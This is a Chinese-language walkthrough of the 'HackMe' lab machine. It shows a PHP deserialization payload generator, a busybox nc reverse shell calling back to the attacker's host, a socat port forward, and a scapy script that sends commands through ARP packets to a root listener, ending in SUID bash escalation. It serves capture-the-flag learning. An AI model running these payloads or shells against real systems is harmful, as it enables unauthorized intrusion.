---
date: 2026-04-11T12:30:00Z
title : 'MazeSec-HackMe'
categories:
  - Target Machine
tags:
  - mazesec
---

## 信息收集

```bash
$ nmap -p- 192.168.1.181 --min-rate 5000 -o nmapscan/ports
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-11 08:28 -0400
Nmap scan report for hackme.lan (192.168.1.181)
Host is up (0.0021s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE
80/tcp open  http
MAC Address: 08:00:27:54:95:7B (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 7.57 seconds

$ nmap -sVC -O -p 80 192.168.1.181 -oN nmapscan/nmap_tcp
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-11 08:29 -0400
Nmap scan report for hackme.lan (192.168.1.181)
Host is up (0.00050s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: Site doesn't have a title (image/jpeg).
MAC Address: 08:00:27:54:95:7B (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.37 seconds
```

```bash
$ http GET http://192.168.1.181 
HTTP/1.1 200 OK
Connection: Keep-Alive
Content-Type: image/jpeg
Date: Sat, 11 Apr 2026 12:30:29 GMT
Keep-Alive: timeout=5, max=100
Server: Apache/2.4.62 (Debian)
Transfer-Encoding: chunked



+-----------------------------------------+
| NOTE: binary data not shown in terminal |
+-----------------------------------------+
```

我们把这个图片拿下来  

```bash
$ curl -o image http://192.168.1.181 
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                  Dload  Upload  Total   Spent   Left   Speed
100 214.2k   0 214.2k   0      0  8.44M      0                              0

$ file image    
image: JPEG image data, Exif standard: [TIFF image data, big-endian, direntries=6, orientation=upper-left, xresolution=86, yresolution=94, resolutionunit=2], baseline, precision 8, 1035x1011, components 3

$ mv image image.jpg
```

![](./img/1.png)

```bash
$ stegcracker image.jpg /usr/share/wordlists/rockyou.txt 
```

跑了一下没跑出来，我们换个思路  

```bash
$ strings image.jpg
```

可以看到底下有php代码  

```php

class Starter {
    public $obj;
    public function execute() {
        echo $this->obj;  
    }
class Middle {
    public $target;
    public function __toString() {
        return $this->target->run();
    }
class Runner {
    public $command;
    public function run() {
        system($this->command);
    }
if (isset($_POST['data'])) {
    $data = base64_decode($_POST['data']);
    if ($data !== false) {
        $obj = unserialize($data);
        if (is_object($obj) && method_exists($obj, 'execute')) {
            $obj->execute();
        }
    }
    exit;
...
```

还有一个 joker:@-joker-@-123421-@ 的信息

**payload.php:**
```php
<?php
class Starter {
    public $obj;
}
class Middle {
    public $target;
}
class Runner {
    public $command;
}

$runner = new Runner();
$runner->command = 'id'; // command

$middle = new Middle();
$middle->target = $runner;

$starter = new Starter();
$starter->obj = $middle;

echo base64_encode(serialize($starter));
?>
```

这玩意像 CTF 题目，哈哈  

```bash
$ curl -X POST http://192.168.1.181/ -d 'data=Tzo3OiJTdGFydGVyIjoxOntzOjM6Im9iaiI7Tzo2OiJNaWRkbGUiOjE6e3M6NjoidGFyZ2V0IjtPOjY6IlJ1bm5lciI6MTp7czo3OiJjb21tYW5kIjtzOjI6ImlkIjt9fX0='                
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```bash
$ php payload.php
Tzo3OiJTdGFydGVyIjoxOntzOjM6Im9iaiI7Tzo2OiJNaWRkbGUiOjE6e3M6NjoidGFyZ2V0IjtPOjY6IlJ1bm5lciI6MTp7czo3OiJjb21tYW5kIjtzOjM1OiJidXN5Ym94IG5jIDE5Mi4xNjguMS4xMzIgMTIzNCAtZSBzaCI7fX19                                                                                                                                                                        
[9:10:53] with dingtom@192.168.1.132 in dingtom
$ cat payload.php | grep command
    public $command;
$runner->command = 'busybox nc 192.168.1.132 1234 -e sh';
                                                                                                                                                                        
[9:11:02] with dingtom@192.168.1.132 in dingtom
$ curl -X POST http://192.168.1.181/ -d 'data=Tzo3OiJTdGFydGVyIjoxOntzOjM6Im9iaiI7Tzo2OiJNaWRkbGUiOjE6e3M6NjoidGFyZ2V0IjtPOjY6IlJ1bm5lciI6MTp7czo3OiJjb21tYW5kIjtzOjM1OiJidXN5Ym94IG5jIDE5Mi4xNjguMS4xMzIgMTIzNCAtZSBzaCI7fX19'

```

## 权限提升

```bash
(remote) www-data@hackme:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```bash
(remote) www-data@hackme:/var/www/html$ cat /etc/passwd | grep -v nologin
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
joker:x:1000:1000::/home/joker:/bin/bash
```

```bash
(remote) www-data@hackme:/home$ ls -al
total 12
drwxr-xr-x  3 root  root  4096 Mar 12 12:02 .
drwxr-xr-x 18 root  root  4096 Mar 18  2025 ..
drwx------  3 joker joker 4096 Mar 17 09:29 joker
```

他这个名字叫 joker 总感觉有点东西，我们直接 linpeas -a 测试一下  

```bash
(local) pwncat$ upload vuln_helper/linpeas.sh
./linpeas.sh ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100.0% • 840.1/840.1 KB • ? • 0:00:00
[09:15:43] uploaded 840.14KiB in 0.45 seconds
```

cloud 太慢了我们优化一下  

```bash
(remote) www-data@hackme:/tmp$ bash linpeas.sh -o 'system_information,container,procs_crons_timers_srvcs_sockets,network_information,users_information,software_informat
ion,interesting_perms_files,interesting_files,api_keys_regex'
```

检测了一下没啥东西，然后发现凭据我们已经知道了  

```
joker : @-joker-@-123421-@
```

```bash
(remote) www-data@hackme:/tmp$ su joker # 登录不上，应该限制 pam 之类的东西了
Password: 
su: Authentication failure

(remote) www-data@hackme:/tmp$ ssh joker@localhost
The authenticity of host 'localhost (127.0.0.1)' can't be established.
ECDSA key fingerprint is SHA256:IV6iZTL6D//1Ojh0d8XoSMepPgjyUfV/FpQmf3q35Hg.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Could not create directory '/var/www/.ssh' (Permission denied).
Failed to add the host to the list of known hosts (/var/www/.ssh/known_hosts).
========== ARP Scan Result (Updated at 2026-03-11 13:25:17) ==========

192.168.64.1    1e:57:dc:84:53:64 Unknown
192.168.64.12   1e:b4:39:27:72:19 Unknown
joker@localhost's password: 
Linux hackme 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
joker@hackme:~$ 
```

```bash
joker@hackme:~$ cat user.txt 
flag{user-bGwxMDQ1NjcgaXMgYXdlc29tZSE}
```

```bash
(remote) www-data@hackme:/tmp$ nohup ./socat TCP-LISTEN:2222,fork TCP4:127.0.0.1:22 &
```

这样连上去吧，方便一点  
这玩意用不了 64 位版本的  

```bash
joker@hackme:~$ chmod +x pspy32
joker@hackme:~$ ./pspy32
...
2026/04/11 09:34:09 CMD: UID=0     PID=9      | 
2026/04/11 09:34:09 CMD: UID=0     PID=8      | 
2026/04/11 09:34:09 CMD: UID=0     PID=6      | 
2026/04/11 09:34:09 CMD: UID=0     PID=4      | 
2026/04/11 09:34:09 CMD: UID=0     PID=3      | 
2026/04/11 09:34:09 CMD: UID=0     PID=2      | 
2026/04/11 09:34:09 CMD: UID=0     PID=1      | /sbin/init 
2026/04/11 09:34:10 CMD: UID=0     PID=25080  | /usr/bin/python3 /root/arp_server.py 
2026/04/11 09:34:10 CMD: UID=0     PID=25083  | /sbin/init 
2026/04/11 09:34:10 CMD: UID=0     PID=25084  | (bash) 
2026/04/11 09:34:10 CMD: UID=0     PID=25085  | /bin/bash -c sleep 10 && systemctl restart arp-listener.service 
2026/04/11 09:34:11 CMD: UID=0     PID=25086  | /usr/bin/python3 /root/arp_server.py 
2026/04/11 09:34:12 CMD: UID=0     PID=25087  | uptime 
2026/04/11 09:34:18 CMD: UID=0     PID=25088  | 
2026/04/11 09:34:19 CMD: UID=0     PID=25089  | 
2026/04/11 09:34:20 CMD: UID=0     PID=25090  | 
2026/04/11 09:34:20 CMD: UID=0     PID=25092  | /sbin/init 
2026/04/11 09:34:20 CMD: UID=0     PID=25091  | /sbin/init 
2026/04/11 09:34:20 CMD: UID=0     PID=25093  | /bin/bash -c sleep 10 && systemctl restart arp-listener.service 
2026/04/11 09:34:21 CMD: UID=0     PID=25094  | 
2026/04/11 09:34:30 CMD: UID=0     PID=25096  | (bash) 
2026/04/11 09:34:30 CMD: UID=0     PID=25095  | /sbin/init 
2026/04/11 09:34:30 CMD: UID=0     PID=25097  | /bin/bash -c sleep 10 && systemctl restart arp-listener.service 
2026/04/11 09:34:31 CMD: UID=0     PID=25098  | /usr/bin/python3 /root/arp_server.py 
2026/04/11 09:34:40 CMD: UID=0     PID=25099  | /sbin/init 
2026/04/11 09:34:40 CMD: UID=0     PID=25100  | (bash) 
2026/04/11 09:34:40 CMD: UID=0     PID=25101  | /bin/bash -c sleep 10 && systemctl restart arp-listener.service 
2026/04/11 09:34:40 CMD: UID=0     PID=25102  | 
2026/04/11 09:34:41 CMD: UID=0     PID=25103  | /usr/bin/python3 /root/arp_server.py
```

可以看到有个 arp 的 server  
可以联想到前面在登录 joker 用户的时候有个 banner，所以我们尝试一下进行 ssh 登录并同时抓个包  

```bash
# Session 1
$ ssh joker@192.168.1.181 -p 2222

# Session 2
$ sudo tcpdump -i eth0 host 192.168.1.181 -A -w arp.pcap
tcpdump: listening on eth0, link-type EN10MB (Ethernet), snapshot length 262144 bytes

```

![](./img/2.png)

```bash
$ sudo tcpdump -r arp.pcap -A
09:43:42.168311 ARP, Request who-has kali tell hackme.lan, length 46
..........'T.{................................
09:43:42.168326 ARP, Reply kali is-at 00:0c:29:09:4b:2d (oui Unknown), length 28
..........)     K-......'T.{....
09:43:42.184023 ARP, Request who-has hackme.lan tell kali, length 28
..........)     K-..............
09:43:42.184610 ARP, Reply hackme.lan is-at 08:00:27:54:95:7b (oui Unknown), length 46
..........'T.{......)   K-......................
09:43:42.229752 ARP, Reply hackme.lan is-at 08:00:27:54:95:7b (oui Unknown), length 94
..........'T.{......)   K-....CMD: 09:43:42 up  1:38,  0 users,  load average: 0.00, 0.03, 0.08
```

这个地方我确实没想到，哈哈，竟然是可以执行  

```bash
joker@hackme:~$ ls -al /etc/systemd/system/ 
total 36
drwxr-xr-x 7 root root 4096 Mar 17 06:49 .
drwxr-xr-x 5 root root 4096 Mar 18  2025 ..
-rw-r--r-- 1 root root  287 Mar 17 06:49 arp-listener.service
lrwxrwxrwx 1 root root   45 Mar 18  2025 dbus-org.freedesktop.timesync1.service -> /lib/systemd/system/systemd-timesyncd.service
drwxr-xr-x 2 root root 4096 Mar 18  2025 getty.target.wants
lrwxrwxrwx 1 root root    9 Apr 11  2025 inspircd.service -> /dev/null
-rw-r--r-- 1 root root  323 Apr  4  2025 irc_bot.service
drwxr-xr-x 2 root root 4096 Mar 12 11:23 multi-user.target.wants
drwxr-xr-x 2 root root 4096 Mar 18  2025 network-online.target.wants
lrwxrwxrwx 1 root root   31 Mar 18  2025 sshd.service -> /lib/systemd/system/ssh.service
drwxr-xr-x 2 root root 4096 Mar 18  2025 sysinit.target.wants
lrwxrwxrwx 1 root root   35 Mar 18  2025 syslog.service -> /lib/systemd/system/rsyslog.service
drwxr-xr-x 2 root root 4096 Apr  1  2025 timers.target.wants

joker@hackme:~$ cat /etc/systemd/system/arp-listener.service 
[Unit]
Description=ARP Command Listener
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 /root/arp_server.py
ExecStartPost=/bin/bash -c 'sleep 10 && systemctl restart arp-listener.service'
Restart=always
RestartSec=3
User=root

[Install]
WantedBy=multi-user.target
```

叫做 ARP Command Listener  


这里有很多坑，首先不能够命令带空格，然后不能有重定向，然后是必须有 #!/bin/bash

>#!/bin/bash 叫做 Shebang（释伴行），写在脚本文件的第一行，用来告诉系统用哪个解释器来执行这个脚本。


**exp.py:**
```python
#!/usr/bin/env python3
import sys
from scapy.all import *

TARGET = "192.168.1.181"
INTERFACE = "eth0"

def execute_command(command):
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff")
    pkt /= ARP(pdst=TARGET)
    pkt /= Raw(load=f"CMD:{command}")
    
    sendp(pkt, iface=INTERFACE, verbose=False)
    
    packets = sniff(filter=f"arp and host {TARGET}", timeout=10, iface=INTERFACE)
    for pkt in packets:
        if Raw in pkt:
            return pkt[Raw].load.decode('utf-8', errors='ignore')
    return "No response"

command = '/tmp/a'
result = execute_command(command)
print(result)
```

```bash
$ sudo python exp.py 
```

```bash
$ sudo tcpdump -i eth0 host 192.168.1.181 -A
...
10:26:52.629082 ARP, Reply hackme.lan is-at 08:00:27:54:95:7b (oui Unknown), length 46
..........'T.{......)   K-......................
10:26:52.685538 ARP, Reply hackme.lan is-at 08:00:27:54:95:7b (oui Unknown), length 46
..........'T.{......)   K-....OK................
```

```bash
joker@hackme:/tmp$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1168776 Apr 18  2019 /bin/bash
joker@hackme:/tmp$ bash -p
bash-5.0# id
uid=1000(joker) gid=1000(joker) euid=0(root) groups=1000(joker)

bash-5.0# cd /root

bash-5.0# cat root.txt 
flag{root-bGwxMDQ1NjcgaXMgYXdlc29tZSEgQWJzb2x1dGVseSBhd2Vzb21lIQ}
```

---
Done.